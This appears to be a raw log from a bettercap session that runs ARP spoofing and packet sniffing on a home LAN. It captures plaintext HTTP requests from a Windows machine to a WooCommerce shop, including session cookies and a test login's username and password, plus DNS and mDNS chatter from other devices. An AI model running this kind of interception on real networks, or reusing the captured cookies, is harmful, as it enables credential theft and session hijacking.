192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (745 B application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (2.0 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (2.0 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH POST unicornitems.com/?ga_action=googleanalytics_get_script

POST /?ga_action=googleanalytics_get_script HTTP/1.1
Host: unicornitems.com
Content-Length: 33
Referer: http://unicornitems.com/my-account/
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
Connection: keep-alive
Accept: */*
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://unicornitems.com
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9

action=googleanalytics_get_script

192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH POST unicornitems.com/wp-admin/admin-ajax.php

POST /wp-admin/admin-ajax.php HTTP/1.1
Host: unicornitems.com
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://unicornitems.com
Referer: http://unicornitems.com/my-account/
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 31
Accept: */*

action=refresh_dynamic_contents

192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH POST unicornitems.com/?ga_action=googleanalytics_get_script
192.168.1.0/24 > 192.168.1.11  »  
POST /?ga_action=googleanalytics_get_script HTTP/1.1
Host: unicornitems.com
Accept: */*
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Referer: http://unicornitems.com/my-account/
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
Content-Length: 33
Connection: keep-alive
Origin: http://unicornitems.com
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9

action=googleanalytics_get_script

192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH POST unicornitems.com/wp-admin/admin-ajax.php

POST /wp-admin/admin-ajax.php HTTP/1.1
Host: unicornitems.com
Connection: keep-alive
Content-Length: 31
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://unicornitems.com
Referer: http://unicornitems.com/my-account/
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
Accept: */*
Accept-Encoding: gzip, deflate

action=refresh_dynamic_contents

192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://arc.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://arc.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/zxcvbn.min.js
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/zxcvbn.min.js
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (8.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (493 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (493 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (206 B application/json; charset=UTF-8)

HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Content-Type: application/json; charset=UTF-8
Date: Sat, 29 Oct 2022 17:38:44 GMT
Server: Apache
X-Powered-By: PHP/7.3.33
X-Frame-Options: SAMEORIGIN
Keep-Alive: timeout=5
Pragma: no-cache
X-Robots-Tag: noindex
Cache-Control: no-cache, must-revalidate, max-age=0
Vary: Accept-Encoding
Connection: Keep-Alive
Access-Control-Allow-Origin: http://unicornitems.com
X-Content-Type-Options: nosniff
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Referrer-Policy: strict-origin-when-cross-origin

{
  "cart_count_products": 0,
  "cart_total": "<span class=\"woocommerce-Price-amount amount\"><span class=\"woocommerce-Price-currencySymbol\">&#36;<\/span>0.00<\/span>",
  "cart_count_products_with_label": "0 items"
}

192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (206 B application/json; charset=UTF-8)

HTTP/1.1 200 OK
Keep-Alive: timeout=5
Server: Apache
Pragma: no-cache
Referrer-Policy: strict-origin-when-cross-origin
Vary: Accept-Encoding
Content-Type: application/json; charset=UTF-8
Access-Control-Allow-Credentials: true
X-Robots-Tag: noindex
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Date: Sat, 29 Oct 2022 17:38:44 GMT
X-Powered-By: PHP/7.3.33
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Access-Control-Allow-Origin: http://unicornitems.com
Cache-Control: no-cache, must-revalidate, max-age=0
Connection: Keep-Alive

{
  "cart_count_products": 0,
  "cart_total": "<span class=\"woocommerce-Price-amount amount\"><span class=\"woocommerce-Price-currencySymbol\">&#36;<\/span>0.00<\/span>",
  "cart_count_products_with_label": "0 items"
}

192.168.1.0/24 > 192.168.1.11  » [13:38:49] [net.sniff.https] sni 192 > https://gateway.icloud.com
192.168.1.0/24 > 192.168.1.11  » [13:38:49] [net.sniff.https] sni 192 > https://gateway.icloud.com
192.168.1.0/24 > 192.168.1.11  » [13:38:50] [net.sniff.https] sni 192 > https://gsa.apple.com
192.168.1.0/24 > 192.168.1.11  » [13:38:50] [net.sniff.https] sni 192 > https://gsa.apple.com
192.168.1.0/24 > 192.168.1.11  » [13:38:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:38:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
[13:38:53] [net.sniff.https] sni 192 > https://mobile.launchdarkly.com
192.168.1.0/24 > 192.168.1.11  » [13:38:53] [net.sniff.https] sni 192 > https://mobile.launchdarkly.com
192.168.1.0/24 > 192.168.1.11  » [13:38:54] [net.sniff.mdns] mdns MELIH : PTR query for _microsoft_mcc._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:54] [net.sniff.mdns] mdns fe80::bcf0:1f46:80e3:5f : PTR query for _microsoft_mcc._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:54] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:55] [net.sniff.mdns] mdns fe80::bcf0:1f46:80e3:5f : PTR query for _microsoft_mcc._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:55] [net.sniff.mdns] mdns MELIH : PTR query for _microsoft_mcc._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:55] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:57] [net.sniff.https] sni 192 > https://mobile.launchdarkly.com
192.168.1.0/24 > 192.168.1.11  » [13:38:57] [net.sniff.https] sni 192 > https://mobile.launchdarkly.com
192.168.1.0/24 > 192.168.1.11  » [13:38:57] [net.sniff.https] sni MELIH > https://nleditor.osi.office.net
192.168.1.0/24 > 192.168.1.11  » [13:38:57] [net.sniff.https] sni MELIH > https://nleditor.osi.office.net
192.168.1.0/24 > 192.168.1.11  » [13:38:59] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:00] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:04] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:05] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
[13:39:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:39:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:39:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:39:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:39:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:11] [net.sniff.https] sni MELIH > https://array506.prod.do.dsp.mp.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:39:11] [net.sniff.https] sni MELIH > https://array506.prod.do.dsp.mp.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:39:11] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:39:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:15] [net.sniff.http.request] http MELIH POST unicornitems.com/my-account/

POST /my-account/ HTTP/1.1
Host: unicornitems.com
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: keep-alive
Content-Length: 94
Upgrade-Insecure-Requests: 1
Referer: http://unicornitems.com/my-account/
Cache-Control: max-age=0
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
Origin: http://unicornitems.com

username=test&password=test&_wpnonce=198f9d9641&_wp_http_referer=/my-account/&login=Log in

192.168.1.0/24 > 192.168.1.11  » [13:39:15] [net.sniff.http.request] http MELIH POST unicornitems.com/my-account/

POST /my-account/ HTTP/1.1
Host: unicornitems.com
Content-Length: 94
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Referer: http://unicornitems.com/my-account/
Accept-Encoding: gzip, deflate
Connection: keep-alive
Cache-Control: max-age=0
Origin: http://unicornitems.com
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            

username=test&password=test&_wpnonce=198f9d9641&_wp_http_referer=/my-account/&login=Log in

192.168.1.0/24 > 192.168.1.11  » [13:39:16] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (5.3 kB text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:39:16] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (916 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:39:16] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:39:16] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:39:16] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:39:16] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.request] http MELIH POST unicornitems.com/?ga_action=googleanalytics_get_script

POST /?ga_action=googleanalytics_get_script HTTP/1.1
Host: unicornitems.com
Connection: keep-alive
Content-Length: 33
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://unicornitems.com
Accept-Encoding: gzip, deflate
Accept: */*
X-Requested-With: XMLHttpRequest
Referer: http://unicornitems.com/my-account/
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            

action=googleanalytics_get_script

192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.request] http MELIH POST unicornitems.com/?ga_action=googleanalytics_get_script

POST /?ga_action=googleanalytics_get_script HTTP/1.1
Host: unicornitems.com
Accept: */*
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
Connection: keep-alive
Content-Length: 33
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://unicornitems.com
Referer: http://unicornitems.com/my-account/
Accept-Encoding: gzip, deflate
X-Requested-With: XMLHttpRequest

action=googleanalytics_get_script

192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.request] http MELIH POST unicornitems.com/wp-admin/admin-ajax.php
192.168.1.0/24 > 192.168.1.11  »  
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: unicornitems.com
Connection: keep-alive
Content-Length: 31
Accept: */*
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Origin: http://unicornitems.com
Referer: http://unicornitems.com/my-account/
Accept-Language: en-US,en;q=0.9
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Accept-Encoding: gzip, deflate
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
X-Requested-With: XMLHttpRequest

action=refresh_dynamic_contents

192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.request] http MELIH POST unicornitems.com/wp-admin/admin-ajax.php

POST /wp-admin/admin-ajax.php HTTP/1.1
Host: unicornitems.com
Content-Length: 31
Accept: */*
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://unicornitems.com
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw; _ga=GA1.2.2141742236.1667065110; _gid=GA1.2.871376615.1667065110; _gat=1                                                                                                            
Connection: keep-alive
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Referer: http://unicornitems.com/my-account/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9

action=refresh_dynamic_contents

192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (493 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (493 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (206 B application/json; charset=UTF-8)

HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
X-Content-Type-Options: nosniff
Vary: Accept-Encoding
Keep-Alive: timeout=5
Server: Apache
Access-Control-Allow-Origin: http://unicornitems.com
Content-Type: application/json; charset=UTF-8
Date: Sat, 29 Oct 2022 17:39:17 GMT
Referrer-Policy: strict-origin-when-cross-origin
X-Robots-Tag: noindex
Connection: Upgrade, Keep-Alive
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Cache-Control: no-cache, must-revalidate, max-age=0
X-Frame-Options: SAMEORIGIN
Upgrade: h2,h2c
X-Powered-By: PHP/7.3.33
Pragma: no-cache

{
  "cart_count_products": 0,
  "cart_total": "<span class=\"woocommerce-Price-amount amount\"><span class=\"woocommerce-Price-currencySymbol\">&#36;<\/span>0.00<\/span>",
  "cart_count_products_with_label": "0 items"
}

192.168.1.0/24 > 192.168.1.11  » [13:39:17] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (206 B application/json; charset=UTF-8)

HTTP/1.1 200 OK
Cache-Control: no-cache, must-revalidate, max-age=0
X-Frame-Options: SAMEORIGIN
X-Powered-By: PHP/7.3.33
Pragma: no-cache
Access-Control-Allow-Origin: http://unicornitems.com
Access-Control-Allow-Credentials: true
Vary: Accept-Encoding
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Connection: Upgrade, Keep-Alive
Content-Type: application/json; charset=UTF-8
Date: Sat, 29 Oct 2022 17:39:17 GMT
Server: Apache
X-Robots-Tag: noindex
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Upgrade: h2,h2c
Keep-Alive: timeout=5

{
  "cart_count_products": 0,
  "cart_total": "<span class=\"woocommerce-Price-amount amount\"><span class=\"woocommerce-Price-currencySymbol\">&#36;<\/span>0.00<\/span>",
  "cart_count_products_with_label": "0 items"
}

192.168.1.0/24 > 192.168.1.11  » [13:39:22] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:22] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:24] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:25] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:29] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:30] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:33] [net.sniff.http.request] http 192 GET m.exploreanalog.com/svj/prt?po=100262&we=F059F9DC-EC55-55B6-8454-C07E6B39E6B1&ty=CLang
192.168.1.0/24 > 192.168.1.11  » [13:39:33] [net.sniff.http.request] http 192 GET m.exploreanalog.com/svj/prt?po=100262&we=F059F9DC-EC55-55B6-8454-C07E6B39E6B1&ty=CLang
192.168.1.0/24 > 192.168.1.11  » [13:39:34] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:34] [net.sniff.http.request] http MELIH GET msedge.b.tlu.dl.delivery.mp.microsoft.com/filestreamingservice/files/2c8a2ff1-abaf-46ae-b1ab-1a5b9b4c072a?P1=166745870...
192.168.1.0/24 > 192.168.1.11  » [13:39:34] [net.sniff.http.request] http MELIH GET msedge.b.tlu.dl.delivery.mp.microsoft.com/filestreamingservice/files/2c8a2ff1-abaf-46ae-b1ab-1a5b9b4c072a?P1=166745870...
192.168.1.0/24 > 192.168.1.11  » [13:39:34] [net.sniff.http.response] http 8.238.52.254:80 200 OK -> MELIH (46 kB application/x-chrome-extension)
192.168.1.0/24 > 192.168.1.11  » [13:39:34] [net.sniff.http.response] http 8.238.52.254:80 200 OK -> MELIH (571 B application/x-chrome-extension)
192.168.1.0/24 > 192.168.1.11  » [13:39:35] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:39:35] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:39:35] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:39:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:39:54] [net.sniff.dns] dns gateway > MELIH : self.events.data.microsoft.com is 51.11.192.50
192.168.1.0/24 > 192.168.1.11  » [13:39:54] [net.sniff.dns] dns gateway > MELIH : self.events.data.microsoft.com is 51.11.192.50
192.168.1.0/24 > 192.168.1.11  » [13:39:54] [net.sniff.https] sni MELIH > https://self.events.data.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:39:54] [net.sniff.https] sni MELIH > https://self.events.data.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:39:58] [net.sniff.dns] dns gateway > 192.168.1.3 : https://app-measurement.com/sdk-exp is gateway
192.168.1.0/24 > 192.168.1.11  » [13:39:58] [net.sniff.dns] dns gateway > 192.168.1.3 : https://app-measurement.com/sdk-exp is gateway
192.168.1.0/24 > 192.168.1.11  » [13:39:59] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:40:00] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » help

           help MODULE : List available commands or show module specific help if no module name is provided.
                active : Show information about active modules.
                  quit : Close the session and exit.
         sleep SECONDS : Sleep for the given amount of seconds.
              get NAME : Get the value of variable NAME, use * alone for all, or NAME* as a wildcard.
        set NAME VALUE : Set the VALUE of variable NAME.
  read VARIABLE PROMPT : Show a PROMPT to ask the user for input that will be saved inside VARIABLE.
                 clear : Clear the screen.
        include CAPLET : Load and run this caplet in the current session.
             ! COMMAND : Execute a shell command and print its output.
        alias MAC NAME : Assign an alias to a given endpoint given its MAC address.

Modules

      any.proxy > not running
       api.rest > not running
      arp.spoof > running
             c2 > not running
        caplets > not running
    dhcp6.spoof > not running
      dns.spoof > not running
  events.stream > running
            hid > not running
     http.proxy > not running
    http.server > not running
    https.proxy > not running
   https.server > not running
    mac.changer > not running
    mdns.server > not running
   mysql.server > not running
      ndp.spoof > not running
      net.probe > running
      net.recon > running
      net.sniff > running
   packet.proxy > not running
       syn.scan > not running
      tcp.proxy > not running
         ticker > not running
             ui > not running
         update > not running
           wifi > not running
            wol > not running

192.168.1.0/24 > 192.168.1.11  » [13:40:04] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:40:05] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:40:06] [net.sniff.mdns] mdns 192 : PTR query for _spotify-connect._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:40:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:40:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:40:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
